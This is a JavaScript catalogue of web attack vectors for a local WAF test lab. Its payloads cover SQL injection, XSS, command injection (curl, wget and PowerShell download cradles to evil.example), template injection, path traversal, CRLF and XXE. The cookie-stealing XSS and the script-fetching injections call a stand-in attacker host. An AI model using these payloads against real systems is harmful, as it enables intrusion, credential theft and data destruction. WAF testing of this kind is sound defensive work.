// The attack catalogue: 100 vectors across 18 families.
//
// Two kinds of entry, and the difference is the point:
//   mode:"real" - the vector has a real request that can be sent at the Thertix/Sentinel
//                 gateway on your own machine. In the local lab it is actually sent and the
//                 verdict is whatever the gateway answers. On the hosted page it is only
//                 evaluated against the same WAF rule set, in the browser, and never sent.
//   mode:"sim"  - the vector cannot run against your own web app (it needs a target you do
//                 not own: a Wi-Fi access point, a DNS resolver, a victim's browser, a
//                 third party's cloud bucket). It is labelled simulation-only, with the
//                 reason on the entry. No result is ever invented for it.
//
// Placeholders in a request template: {p} raw payload, {u} URL-encoded, {j} JSON-escaped.
(function (root, factory) {
  var api = factory();
  root.SENTINEL_CATALOG = api;
  if (typeof module !== 'undefined' && module.exports) module.exports = api;
})(typeof globalThis !== 'undefined' ? globalThis : this, function () {
  var FAMILIES = [
    { id: 'sqli',   code: 'SQLI',  name: 'SQL injection',          owasp: 'A03:2021 Injection',            layer: 'WAF',  what: 'SQL that ends up in a query as code instead of data.' },
    { id: 'xss',    code: 'XSS',   name: 'Cross-site scripting',   owasp: 'A03:2021 Injection',            layer: 'WAF',  what: 'Markup that runs as script in another user\u2019s browser.' },
    { id: 'cmdi',   code: 'CMDI',  name: 'Command injection',      owasp: 'A03:2021 Injection',            layer: 'WAF',  what: 'Shell metacharacters that chain a second command onto a system call.' },
    { id: 'tmpl',   code: 'TMPL',  name: 'Template injection',     owasp: 'A03:2021 Injection',            layer: 'WAF',  what: 'Template syntax a server-side renderer evaluates instead of printing.' },
    { id: 'query',  code: 'QINJ',  name: 'Query operators',        owasp: 'A03:2021 Injection',            layer: 'WAF',  what: 'Operators in a NoSQL, LDAP or XPath filter, so it matches everything.' },
    { id: 'file',   code: 'FILE',  name: 'File & path',            owasp: 'A01:2021 Broken Access Control', layer: 'WAF', what: 'Paths that walk out of the web root, or files that should never be served.' },
    { id: 'proto',  code: 'PROTO', name: 'Protocol & headers',     owasp: 'A05:2021 Misconfiguration',     layer: 'WAF',  what: 'Requests malformed at the HTTP layer, where the parser is the target.' },
    { id: 'auth',   code: 'AUTH',  name: 'Auth & session',         owasp: 'A07:2021 Auth Failures',        layer: 'WAF',  what: 'Guessing, replaying or forging the thing that proves who you are.' },
    { id: 'access', code: 'AC',    name: 'Access control',         owasp: 'A01:2021 Broken Access Control', layer: 'APP', what: 'Asking for a resource that belongs to someone else, or that nobody offered.' },
    { id: 'recon',  code: 'RECON', name: 'Reconnaissance',         owasp: 'A05:2021 Misconfiguration',     layer: 'WAF',  what: 'Quiet requests that map the stack before anything is attacked.' },
    { id: 'bot',    code: 'BOT',   name: 'Bot & rate behaviour',   owasp: 'A04:2021 Insecure Design',      layer: 'ML-1', what: 'Traffic shape rather than payload shape: volume, timing, client identity.' },
    { id: 'data',   code: 'DATA',  name: 'Sensitive data',         owasp: 'A02:2021 Cryptographic Failures', layer: 'WAF', what: 'Secrets or card data sent where they should never travel.' },
    { id: 'parse',  code: 'PARSE', name: 'Parser abuse',           owasp: 'A08:2021 Integrity Failures',   layer: 'APP',  what: 'Input that is valid but expensive: nesting, entities, encodings, size.' },
    { id: 'host',   code: 'HOST',  name: 'Endpoint & host',        owasp: 'Endpoint agent',                layer: 'APP',  what: 'Attacks that land on the machine itself, not on the web app.' },
    { id: 'net',    code: 'NET',   name: 'Network & infrastructure', owasp: 'Network layer',               layer: 'APP',  what: 'Attacks on the wire between machines: routing, spoofing, interception.' },
    { id: 'wifi',   code: 'WIFI',  name: 'Wireless',               owasp: 'Wireless layer',                layer: 'APP',  what: 'Attacks on the radio link: the access point, the handshake, the client.' },
    { id: 'cloud',  code: 'CLOUD', name: 'Cloud & supply chain',   owasp: 'A08:2021 Integrity Failures',   layer: 'APP',  what: 'Weak links outside your code: buckets, registries, build pipelines.' },
    { id: 'social', code: 'SOC',   name: 'Social engineering',     owasp: 'Human layer',                   layer: 'APP',  what: 'Attacks on the person: a page, a message, a pretext.' }
  ];

  var V = [];
  function v(o) { V.push(o); }

  /* ---------------------------------------------------------------- SQL injection (8) */
  v({ id: 'sqli-01', f: 'sqli', n: 'Tautology in a query parameter', sev: 3, layer: 'WAF', rule: 'SQLI-001', mode: 'real',
    w: 'Turns a WHERE clause into a condition that is always true, so a query for one row returns the table.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: "' OR '1'='1'--", note: 'The oldest SQLi there is.' }] });
  v({ id: 'sqli-02', f: 'sqli', n: 'UNION SELECT over a users table', sev: 3, layer: 'WAF', rule: 'SQLI-002', mode: 'real',
    w: 'Appends a second result set, so the reply carries rows the query never selected.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: '1 UNION SELECT username, password FROM users--' }] });
  v({ id: 'sqli-03', f: 'sqli', n: 'Stacked query with DROP TABLE', sev: 3, layer: 'WAF', rule: 'SQLI-003', mode: 'real',
    w: 'Ends the intended statement and runs a destructive one of its own, where the driver allows stacking.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: '1; DROP TABLE items--' }] });
  v({ id: 'sqli-04', f: 'sqli', n: 'Comment terminator after a quote', sev: 2, layer: 'WAF', rule: 'SQLI-004', mode: 'real',
    w: 'Closes the string literal and comments out whatever the app appended, usually a password check.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: "' OR 1=1#" }] });
  v({ id: 'sqli-05', f: 'sqli', n: 'Time-based blind extraction', sev: 3, layer: 'WAF', rule: 'SQLI-005', mode: 'real',
    w: 'Asks the database to pause, so a delayed answer leaks one bit per request without any output.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: "1' AND SLEEP(5)--", note: 'A real hit costs five seconds; a block is instant.' }] });
  v({ id: 'sqli-06', f: 'sqli', n: 'Authentication bypass in a login field', sev: 3, layer: 'WAF', rule: 'SQLI-004', mode: 'real',
    w: 'Comments out the password comparison when the login query is built by string concatenation.',
    probes: [{ m: 'POST', p: '/login', pl: "admin'--", ct: 'application/json', body: '{"username":"{j}","password":"x"}' }] });
  v({ id: 'sqli-07', f: 'sqli', n: 'UNION with NULL padding', sev: 2, layer: 'WAF', rule: 'SQLI-002', mode: 'real',
    w: 'Counts the columns first: the reply breaks only when the padding length is wrong.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: '1 UNION ALL SELECT NULL,NULL,NULL--' }] });
  v({ id: 'sqli-08', f: 'sqli', n: 'Double-encoded tautology', sev: 2, layer: 'WAF', rule: 'MAX-003', mode: 'real',
    w: 'The same tautology, encoded twice, for a filter that decodes exactly once before matching.',
    probes: [{ m: 'GET', p: '/items?id={p}', pl: '%2527%2520OR%25201%253D1--', note: 'MAX-003 only enforces in Max Protection mode.' }] });

  /* ---------------------------------------------------------------- XSS (8) */
  v({ id: 'xss-01', f: 'xss', n: 'Script tag in a search field', sev: 3, layer: 'WAF', rule: 'XSS-001', mode: 'real',
    w: 'The reflected-input case: if the results page prints the term unescaped, the cookie leaves with the page.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '<script>alert(document.cookie)</script>' }] });
  v({ id: 'xss-02', f: 'xss', n: 'Image error handler', sev: 3, layer: 'WAF', rule: 'XSS-002', mode: 'real',
    w: 'No script tag at all: the handler fires when the broken image fails to load.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '<img src=x onerror=alert(1)>' }] });
  v({ id: 'xss-03', f: 'xss', n: 'SVG onload break-out', sev: 3, layer: 'WAF', rule: 'XSS-004', mode: 'real',
    w: 'Closes an attribute value first, then loads a handler from the SVG element.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '"><svg/onload=alert(1)>' }] });
  v({ id: 'xss-04', f: 'xss', n: 'javascript: URL in a link field', sev: 2, layer: 'WAF', rule: 'XSS-003', mode: 'real',
    w: 'A link that runs code when clicked, which survives filters that only look for markup.',
    probes: [{ m: 'GET', p: '/items?id={u}', pl: 'javascript:alert(document.domain)' }] });
  v({ id: 'xss-05', f: 'xss', n: 'Body onload', sev: 2, layer: 'WAF', rule: 'XSS-002', mode: 'real',
    w: 'Runs on page parse, before any interaction, when the payload lands in the body element.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '<body onload=alert(1)>' }] });
  v({ id: 'xss-06', f: 'xss', n: 'Details ontoggle', sev: 2, layer: 'WAF', rule: 'XSS-002', mode: 'real',
    w: 'Fires the moment the element opens, with no click from the victim.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '<details open ontoggle=alert(1)>' }] });
  v({ id: 'xss-07', f: 'xss', n: 'Cookie exfiltration payload', sev: 3, layer: 'WAF', rule: 'XSS-002', mode: 'real',
    w: 'The shape that actually steals a session: it reads document.cookie and ships it out.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '\'><img src=x onerror=fetch(\'https://evil.example/c?d=\'+document.cookie)>' }] });
  v({ id: 'xss-08', f: 'xss', n: 'DOM XSS through a fragment', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'Needs a victim browser running the app\u2019s own client-side code; a request from here cannot prove it, and the payload is in the URL fragment, which is never sent to the server.',
    probes: [{ m: 'GET', p: '/#', q: '#<img src=x onerror=alert(1)>', v: 'P', l: 'APP', s: '.00' }] });

  /* ---------------------------------------------------------------- Command injection (5) */
  v({ id: 'cmdi-01', f: 'cmdi', n: 'Semicolon chained file read', sev: 3, layer: 'WAF', rule: 'CMD-001', mode: 'real',
    w: 'Ends the argument and runs a second command on the host, reading a file the app never serves.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '; cat /etc/passwd' }] });
  v({ id: 'cmdi-02', f: 'cmdi', n: 'Pipe to a command', sev: 3, layer: 'WAF', rule: 'CMD-001', mode: 'real',
    w: 'Feeds the command\u2019s input into another program instead of an argument.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '| whoami' }] });
  v({ id: 'cmdi-03', f: 'cmdi', n: 'Command substitution with $()', sev: 3, layer: 'WAF', rule: 'CMD-001', mode: 'real',
    w: 'Runs a downloaded script inline: the classic first step after a command injection lands.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '$(curl -s https://evil.example/x.sh)' }] });
  v({ id: 'cmdi-04', f: 'cmdi', n: 'AND-chained wget', sev: 3, layer: 'WAF', rule: 'CMD-001', mode: 'real',
    w: 'Chains a download onto the legitimate command so the second step only runs if the first succeeds.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '&& wget https://evil.example/shell.sh' }] });
  v({ id: 'cmdi-05', f: 'cmdi', n: 'PowerShell download cradle', sev: 3, layer: 'WAF', rule: 'CMD-001', mode: 'real',
    w: 'The Windows equivalent: fetch a script in memory and run it, leaving no file behind.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: ';powershell -c "IEX(New-Object Net.WebClient).DownloadString(\'https://evil.example/a.ps1\')"' }] });

  /* ---------------------------------------------------------------- Template injection (5) */
  v({ id: 'tmpl-01', f: 'tmpl', n: 'Jinja arithmetic probe', sev: 2, layer: 'WAF', rule: 'SSTI-001', mode: 'real',
    w: 'Prints 49 instead of the expression if the server renders input as a template.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '{{7*7}}' }] });
  v({ id: 'tmpl-02', f: 'tmpl', n: 'Twig string multiplication', sev: 2, layer: 'WAF', rule: 'SSTI-001', mode: 'real',
    w: 'The Twig-flavoured probe: a different engine, the same question.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: "{{7*'7'}}" }] });
  v({ id: 'tmpl-03', f: 'tmpl', n: 'ERB expression', sev: 2, layer: 'WAF', rule: 'SSTI-001', mode: 'real',
    w: 'Ruby\u2019s inline template tag, evaluated on the server.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '<%= 7*7 %>' }] });
  v({ id: 'tmpl-04', f: 'tmpl', n: 'Spring expression language', sev: 2, layer: 'WAF', rule: 'SSTI-002', mode: 'real',
    w: '${...} is Spring EL and JSP syntax where Jinja uses {{...}}.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '${7*7}' }] });
  v({ id: 'tmpl-05', f: 'tmpl', n: 'Template globals to command execution', sev: 3, layer: 'WAF', rule: 'SSTI-001', mode: 'real',
    w: 'Walks from the template config object to the OS module, which turns a print into a shell.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}" }] });

  /* ---------------------------------------------------------------- Query operators (5) */
  v({ id: 'query-01', f: 'query', n: 'NoSQL $ne login bypass', sev: 3, layer: 'WAF', rule: 'NOSQL-001', mode: 'real',
    w: 'Turns a login filter into "any user whose name is not null", so the password never matters.',
    probes: [{ m: 'POST', p: '/login', pl: '{"$ne":null}', ct: 'application/json', body: '{"username":{"$ne":null},"password":{"$ne":null}}' }] });
  v({ id: 'query-02', f: 'query', n: 'NoSQL $gt on a password field', sev: 3, layer: 'WAF', rule: 'NOSQL-001', mode: 'real',
    w: 'Any value greater than the empty string matches, which is every stored password.',
    probes: [{ m: 'POST', p: '/login', pl: '{"$gt":""}', ct: 'application/json', body: '{"username":{"$gt":""},"password":{"$gt":""}}' }] });
  v({ id: 'query-03', f: 'query', n: 'Bracket-syntax operator', sev: 2, layer: 'WAF', rule: 'NOSQL-002', mode: 'real',
    w: 'The same operator through form encoding, which some parsers expand into an object.',
    probes: [{ m: 'POST', p: '/login', pl: '[$ne]=x', ct: 'application/x-www-form-urlencoded', body: 'username[$ne]=x&password[$ne]=x' }] });
  v({ id: 'query-04', f: 'query', n: '$where server-side sleep', sev: 2, layer: 'WAF', rule: 'NOSQL-001', mode: 'real',
    w: 'Asks the database to evaluate JavaScript, which is code execution inside the query engine.',
    probes: [{ m: 'POST', p: '/login', pl: '{"$where":"sleep(5000)"}', ct: 'application/json', body: '{"username":{"$where":"sleep(5000)"},"password":"x"}' }] });
  v({ id: 'query-05', f: 'query', n: 'LDAP filter break-out', sev: 2, layer: 'WAF', rule: 'LDAP-001', mode: 'real',
    w: 'Closes the filter and opens a wildcard one, so a directory search returns every entry.',
    probes: [{ m: 'GET', p: '/search?q={u}', pl: '*)(uid=*))(|(uid=*' }] });

  /* ---------------------------------------------------------------- File & path (8) */
  v({ id: 'file-01', f: 'file', n: 'Classic ../../ traversal', sev: 3, layer: 'WAF', rule: 'PATH-001', mode: 'real',
    w: 'Dot segments walk out of the served directory to a file on the host.',
    probes: [{ m: 'GET', p: '/download?file={u}', pl: '../../../etc/passwd' }] });
  v({ id: 'file-02', f: 'file', n: 'URL-encoded traversal', sev: 3, layer: 'WAF', rule: 'PATH-001', mode: 'real',
    w: 'Sent already encoded, so a filter that runs before decoding sees nothing.',
    probes: [{ m: 'GET', p: '/download?file={p}', pl: '..%2f..%2f..%2fetc%2fpasswd' }] });
  v({ id: 'file-03', f: 'file', n: 'Doubled-dot filter bypass', sev: 2, layer: 'WAF', rule: 'PATH-001', mode: 'real',
    w: 'A filter that strips ../ once turns ....// into ../ and walks anyway.',
    probes: [{ m: 'GET', p: '/download?file={u}', pl: '....//....//etc/passwd' }] });
  v({ id: 'file-04', f: 'file', n: 'Backslash traversal (Windows)', sev: 3, layer: 'WAF', rule: 'PATH-001', mode: 'real',
    w: 'The Windows form of the same walk, which many filters forget to normalise.',
    probes: [{ m: 'GET', p: '/download?file={u}', pl: '..\\..\\windows\\win.ini' }] });
  v({ id: 'file-05', f: 'file', n: 'Proc environment read', sev: 3, layer: 'WAF', rule: 'PATH-002', mode: 'real',
    w: 'Reads the process environment, where credentials and keys usually sit.',
    probes: [{ m: 'GET', p: '/download?file={u}', pl: '/proc/self/environ' }] });
  v({ id: 'file-06', f: 'file', n: 'Null-byte extension trick', sev: 2, layer: 'WAF', rule: 'PATH-002', mode: 'real',
    w: 'A NUL truncates the path at the C level, so the .png check passes and the .env file is read.',
    probes: [{ m: 'GET', p: '/download?file={p}', pl: '/etc/passwd%00.png' }] });
  v({ id: 'file-07', f: 'file', n: 'Exposed .env file', sev: 3, layer: 'WAF', rule: 'PATH-002', mode: 'real',
    w: 'Asks for the config file directly: one 200 here hands over every secret in the app.',
    probes: [{ m: 'GET', p: '/download?file={u}', pl: '/var/www/.env' }] });
  v({ id: 'file-08', f: 'file', n: 'Remote file inclusion', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Proving it needs a file the app would fetch and execute; his demo app has no include sink, so a 200 would prove nothing.',
    probes: [{ m: 'GET', p: '/page?tpl=', q: 'https://evil.example/shell.txt', v: 'P', l: 'APP', s: '.00' }] });

  /* ---------------------------------------------------------------- Protocol & headers (8) */
  v({ id: 'proto-01', f: 'proto', n: 'CRLF into a Set-Cookie header', sev: 2, layer: 'WAF', rule: 'CRLF-001', mode: 'real',
    w: 'If the value reaches a response header, the injected line becomes a second header the attacker wrote.',
    probes: [{ m: 'GET', p: '/search?q={p}', pl: 'x%0d%0aSet-Cookie:session=attacker' }] });
  v({ id: 'proto-02', f: 'proto', n: 'CRLF into a Location header', sev: 2, layer: 'WAF', rule: 'CRLF-001', mode: 'real',
    w: 'Splits the response and adds a redirect, which turns a reflection into an open redirect.',
    probes: [{ m: 'GET', p: '/search?q={p}', pl: 'x%0d%0aLocation:https://evil.example' }] });
  v({ id: 'proto-03', f: 'proto', n: 'Response splitting into a body', sev: 3, layer: 'WAF', rule: 'CRLF-001', mode: 'real',
    w: 'Ends the headers and writes markup as the response body: a full page takeover from a header.',
    probes: [{ m: 'GET', p: '/search?q={p}', pl: 'x%0d%0a%0d%0a<html>injected</html>' }] });
  v({ id: 'proto-04', f: 'proto', n: 'Host header injection', sev: 2, layer: 'WAF', rule: null, mode: 'real',
    w: 'A forged Host reaches password-reset links and cache keys when the app trusts it.',
    probes: [{ m: 'GET', p: '/', pl: 'evil.example', hd: { Host: 'evil.example' } }] });
  v({ id: 'proto-05', f: 'proto', n: 'Method tampering: PUT to a read endpoint', sev: 2, layer: 'WAF', rule: null, mode: 'real',
    w: 'A method the app never expected sometimes reaches a handler that skips its checks.',
    probes: [{ m: 'PUT', p: '/items?id=1', pl: 'PUT /items?id=1' }] });
  v({ id: 'proto-06', f: 'proto', n: 'TRACE method echo', sev: 1, layer: 'WAF', rule: null, mode: 'real',
    w: 'An echoing TRACE method hands back whatever the request carried, including cookies.',
    probes: [{ m: 'TRACE', p: '/', pl: 'TRACE /' }] });
  v({ id: 'proto-07', f: 'proto', n: 'Oversized header line', sev: 2, layer: 'WAF', rule: null, mode: 'real',
    w: 'A header far past the parser\u2019s buffer: the test is whether the server rejects it cleanly or falls over.',
    probes: [{ m: 'GET', p: '/', pl: 'X-Long', hd: { 'X-Long': 'A' } , repeatHeader: 8000 }] });
  v({ id: 'proto-08', f: 'proto', n: 'HTTP request smuggling (CL.TE)', sev: 3, layer: 'APP', rule: null, mode: 'sim',
    why: 'Smuggling needs two servers that disagree about framing (a proxy in front of an app). A single gateway cannot show the desync, so a result here would be theatre.',
    probes: [{ m: 'POST', p: '/', q: 'Content-Length: 6 / Transfer-Encoding: chunked', v: 'P', l: 'APP', s: '.00' }] });

  /* ---------------------------------------------------------------- Auth & session (8) */
  v({ id: 'auth-01', f: 'auth', n: 'Default admin credentials', sev: 3, layer: 'WAF', rule: 'AUTH-001', mode: 'real',
    w: 'The pair still tried first on every exposed login: admin/admin.',
    probes: [{ m: 'POST', p: '/login', pl: 'admin/admin', ct: 'application/x-www-form-urlencoded', body: 'username=admin&password=admin' }] });
  v({ id: 'auth-02', f: 'auth', n: 'admin / 123456', sev: 3, layer: 'WAF', rule: 'AUTH-001', mode: 'real',
    w: 'The second most common pair, and the one that catches demos left running.',
    probes: [{ m: 'POST', p: '/login', pl: 'admin/123456', ct: 'application/x-www-form-urlencoded', body: 'username=admin&password=123456' }] });
  v({ id: 'auth-03', f: 'auth', n: 'Password brute force', sev: 3, layer: 'ML-1', rule: 'BRUTE-FORCE', mode: 'real',
    w: 'Many wrong passwords on one account. The gateway counts failed logins and bans after five.',
    probes: [{ m: 'POST', p: '/login', pl: 'wrong-1', ct: 'application/json', body: '{"username":"admin","password":"wrong-1"}', repeat: 6 }] });
  v({ id: 'auth-04', f: 'auth', n: 'JWT with alg none', sev: 3, layer: 'APP', rule: null, mode: 'real',
    w: 'A token that declares itself unsigned; a verifier that trusts the header accepts it as anyone.',
    probes: [{ m: 'GET', p: '/dashboard', pl: 'alg:none', hd: { Authorization: 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.' } }] });
  v({ id: 'auth-05', f: 'auth', n: 'Tampered session cookie', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Flips the role inside a base64 cookie to see whether the server ever checks the signature.',
    probes: [{ m: 'GET', p: '/dashboard', pl: 'role=admin', hd: { Cookie: 'session=eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ==' } }] });
  v({ id: 'auth-06', f: 'auth', n: 'Forced browsing to an admin path', sev: 3, layer: 'APP', rule: null, mode: 'real',
    w: 'No link points here, so nothing hides it but the absence of a link: the classic broken access control.',
    probes: [{ m: 'GET', p: '/admin/users', pl: 'GET /admin/users' }] });
  v({ id: 'auth-07', f: 'auth', n: 'Session fixation', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'Proving it needs a real login to succeed and the session to survive it; his demo login accepts one fixed credential and issues no session, so there is nothing to fixate.',
    probes: [{ m: 'GET', p: '/login?sid=', q: 'attacker-chosen-id', v: 'P', l: 'APP', s: '.00' }] });
  v({ id: 'auth-08', f: 'auth', n: 'MFA fatigue burst', sev: 2, layer: 'APP', rule: null, mode: 'sim',
    why: 'It works by pushing real prompts at a real phone until someone taps approve. Nothing in his platform sends push prompts, so it cannot be shown honestly.',
    probes: [{ m: 'POST', p: '/mfa/push ×40', q: 'repeat', v: 'P', l: 'APP', s: '.00' }] });

  /* ---------------------------------------------------------------- Access control (7) */
  v({ id: 'access-01', f: 'access', n: 'IDOR on an object id', sev: 3, layer: 'APP', rule: null, mode: 'real',
    w: 'Asks for the next record by id, which works whenever the app checks login but not ownership.',
    probes: [{ m: 'GET', p: '/items?id=2', pl: 'id=2' }, { m: 'GET', p: '/items?id=999', pl: 'id=999' }] });
  v({ id: 'access-02', f: 'access', n: 'Path-based admin bypass', sev: 3, layer: 'WAF', rule: 'HDR-001', mode: 'real',
    w: 'The path-trick variant: /admin/..;/ or /./admin reaches the same handler through a different route.',
    probes: [{ m: 'GET', p: '/admin/..;/admin/users', pl: '/admin/..;/admin/users' }] });
  v({ id: 'access-03', f: 'access', n: 'Verb tampering past an auth check', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Filters often guard GET and forget HEAD, PATCH or DELETE on the same route.',
    probes: [{ m: 'HEAD', p: '/admin/users', pl: 'HEAD /admin/users' }, { m: 'PATCH', p: '/items?id=1', pl: 'PATCH' }] });
  v({ id: 'access-04', f: 'access', n: 'Mass assignment of a role field', sev: 3, layer: 'APP', rule: null, mode: 'real',
    w: 'Sends a field the form never showed; an app that binds the whole body promotes the account.',
    probes: [{ m: 'POST', p: '/login', pl: 'role:admin', ct: 'application/json', body: '{"username":"demo","password":"demo","role":"admin","is_admin":true}' }] });
  v({ id: 'access-05', f: 'access', n: 'HTTP parameter pollution', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'The same parameter twice: the WAF and the app may pick different ones, and the check lands on the wrong value.',
    probes: [{ m: 'GET', p: '/search?q=safe&q={u}', pl: '<script>alert(1)</script>' }] });
  v({ id: 'access-06', f: 'access', n: 'CORS misconfiguration probe', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Asks for the response with an attacker Origin; a reflected Access-Control-Allow-Origin with credentials is the finding.',
    probes: [{ m: 'GET', p: '/items?id=1', pl: 'Origin: https://evil.example', hd: { Origin: 'https://evil.example' } }] });
  v({ id: 'access-07', f: 'access', n: 'Clickjacking: frameable page', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Checks whether the response refuses framing. Without X-Frame-Options or a CSP frame-ancestors, the page can be overlaid.',
    probes: [{ m: 'GET', p: '/login', pl: 'GET /login', headerCheck: ['x-frame-options', 'content-security-policy'] }] });

  /* ---------------------------------------------------------------- Reconnaissance (6) */
  v({ id: 'recon-01', f: 'recon', n: 'Server banner fingerprint', sev: 1, layer: 'APP', rule: null, mode: 'real',
    w: 'Reads the Server and X-Powered-By headers: the first line of any report on what the app is.',
    probes: [{ m: 'GET', p: '/', pl: 'GET /', headerCheck: ['server', 'x-powered-by'] }] });
  v({ id: 'recon-02', f: 'recon', n: 'OPTIONS method discovery', sev: 1, layer: 'APP', rule: null, mode: 'real',
    w: 'Asks which methods the route allows, which usually maps the API surface for free.',
    probes: [{ m: 'OPTIONS', p: '/', pl: 'OPTIONS /' }] });
  v({ id: 'recon-03', f: 'recon', n: 'robots.txt disclosure', sev: 1, layer: 'APP', rule: null, mode: 'real',
    w: 'A robots file that names /admin or /backup is a map drawn by the owner.',
    probes: [{ m: 'GET', p: '/robots.txt', pl: 'GET /robots.txt' }] });
  v({ id: 'recon-04', f: 'recon', n: 'Spring actuator env probe', sev: 3, layer: 'WAF', rule: 'HDR-001', mode: 'real',
    w: 'A framework panel that dumps configuration and secrets when it is left exposed.',
    probes: [{ m: 'GET', p: '/actuator/env', pl: '/actuator/env' }] });
  v({ id: 'recon-05', f: 'recon', n: 'Exposed git directory', sev: 3, layer: 'WAF', rule: 'HDR-001', mode: 'real',
    w: 'A reachable .git lets anyone rebuild the source, comments and all.',
    probes: [{ m: 'GET', p: '/.git/config', pl: '/.git/config' }] });
  v({ id: 'recon-06', f: 'recon', n: 'Stack trace from a malformed request', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Bad input that makes the app print its framework, version and file paths in the error.',
    probes: [{ m: 'GET', p: '/items?id={p}', pl: '%ff%fe%00', note: 'A malformed id, hoping for a raw exception page.' }] });

  /* ---------------------------------------------------------------- Bot & rate (5) */
  v({ id: 'bot-01', f: 'bot', n: 'Request flood', sev: 2, layer: 'ML-1', rule: 'RATE-LIMIT', mode: 'real',
    w: 'Volume alone: past the per-minute allowance the gateway answers 429 and opens an event.',
    probes: [{ m: 'GET', p: '/search?q=load', pl: 'flood', repeat: 130, note: 'Normal mode allows 120 requests a minute, so this crosses the allowance.' }] });
  v({ id: 'bot-02', f: 'bot', n: 'sqlmap User-Agent', sev: 2, layer: 'WAF', rule: 'MAX-004', mode: 'real',
    w: 'A scanner that announces itself. The cheapest block in the rule set, and it does not fire in a browser.',
    probes: [{ m: 'GET', p: '/search?q=test', pl: 'sqlmap/1.7.2#stable (https://sqlmap.org)', hd: { 'User-Agent': '{p}' } }] });
  v({ id: 'bot-03', f: 'bot', n: 'Nikto User-Agent', sev: 2, layer: 'WAF', rule: 'MAX-004', mode: 'real',
    w: 'The second fingerprint in the same rule, to show it is not one string.',
    probes: [{ m: 'GET', p: '/', pl: 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:000331)', hd: { 'User-Agent': '{p}' } }] });
  v({ id: 'bot-04', f: 'bot', n: 'Spoofed X-Forwarded-For', sev: 2, layer: 'APP', rule: null, mode: 'real',
    w: 'Claims a new source address per request, which defeats a ban list keyed on the client IP.',
    probes: [{ m: 'GET', p: '/search?q=x', pl: 'X-Forwarded-For: 203.0.113.9', hd: { 'X-Forwarded-For': '203.0.113.9' } }] });
  v({ id: 'bot-05', f: 'bot', n: 'Slow-drip low-and-slow scan', sev: 2, layer: 'ML-1', rule: null, mode: 'sim',
    why: 'It is defined by staying under every threshold for hours. A five-second run cannot demonstrate a rate that never trips a rate limiter.',
    probes: [{ m: 'GET', p: '/search ×1 per 5 min', q: 'paced', v: 'P', l: 'APP', s: '.00' }] });

  /* ---------------------------------------------------------------- Sensitive data (4) */
  v({ id: 'data-01', f: 'data', n: 'Visa test card in a query', sev: 3, layer: 'WAF', rule: 'DATA-001', mode: 'real',
    w: 'A Luhn-valid card number in a GET parameter: it lands in every log on the way.',
    probes: [{ m: 'GET', p: '/search?q={p}', pl: '4111111111111111' }] });
  v({ id: 'data-02', f: 'data', n: 'Mastercard number in a body', sev: 3, layer: 'WAF', rule: 'DATA-001', mode: 'real',
    w: 'The same leak through a POST body, which is where a careless client puts it.',
    probes: [{ m: 'POST', p: '/login', pl: '5500005555555559', ct: 'application/json', body: '{"username":"x","password":"{j}"}' }] });
  v({ id: 'data-03', f: 'data', n: 'Private key block in a request', sev: 3, layer: 'WAF', rule: null, mode: 'real',
    w: 'A pasted PEM key. If nothing stops it, the key is in the request log for good.',
    probes: [{ m: 'POST', p: '/login', pl: '-----BEGIN RSA PRIVATE KEY-----', ct: 'text/plain', body: '-----BEGIN RSA PRIVATE KEY-----\\nMIIEowIBAAKCAQEA\\n-----END RSA PRIVATE KEY-----' }] });
  v({ id: 'data-04', f: 'data', n: 'Cloud access key in a URL', sev: 3, layer: 'WAF', rule: null, mode: 'real',
    w: 'An AKIA-style key id and secret, the shape a leaked .env produces.',
    probes: [{ m: 'GET', p: '/search?q=AKIA{QWERTYUIOPASDFGH}&secret={u}', pl: 'AKIAQWERTYUIOPASDFGH', note: 'A key id with a matching secret, sent as a query string.' }] });

  /* ---------------------------------------------------------------- Parser abuse (5) */
  v({ id: 'parse-01', f: 'parse', n: 'XML external entity read', sev: 3, layer: 'WAF', rule: 'XXE-001', mode: 'real',
    w: 'An entity that resolves to a local file and gets printed in the reply.',
    probes: [{ m: 'POST', p: '/import', pl: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', ct: 'text/plain;charset=UTF-8', body: '{p}' }] });
  v({ id: 'parse-02', f: 'parse', n: 'Billion laughs entity expansion', sev: 2, layer: 'WAF', rule: 'XXE-002', mode: 'real',
    w: 'No file read: nested entities expand until the parser runs out of memory.',
